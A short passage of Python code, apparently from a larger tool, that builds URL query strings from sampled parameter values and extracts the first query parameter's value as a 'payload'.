    base = {p: _sample_value(p) for p in (h.meta.get("params") or [])}
    base.update(params)
    return urlencode(base)


def _payload_of(url: str) -> str | None:
    qs = parse_qsl(urlsplit(url).query, keep_blank_values=True)
    return qs[0][1] if qs else None
